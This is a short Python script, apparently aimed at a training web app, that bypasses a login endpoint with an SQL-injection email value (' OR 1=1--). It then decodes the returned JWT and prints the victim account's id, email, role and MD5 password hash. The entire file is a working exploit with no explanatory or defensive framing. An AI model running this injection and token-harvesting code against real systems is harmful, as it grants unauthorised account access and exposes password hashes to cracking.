import urllib.request, json, base64

payload = b'{"email":"\' OR 1=1--","password":"x"}'
req = urllib.request.Request(
    "http://target:3000/rest/user/login",
    data=payload,
    headers={"Content-Type": "application/json"},
)
tok = json.load(urllib.request.urlopen(req))["authentication"]["token"]
seg = tok.split(".")[1]
seg += "=" * (-len(seg) % 4)
d = json.loads(base64.urlsafe_b64decode(seg))["data"]
print("id    :", d["id"])
print("email :", d["email"])
print("role  :", d["role"])
print("pwd   :", d["password"], "(MD5 hash)")
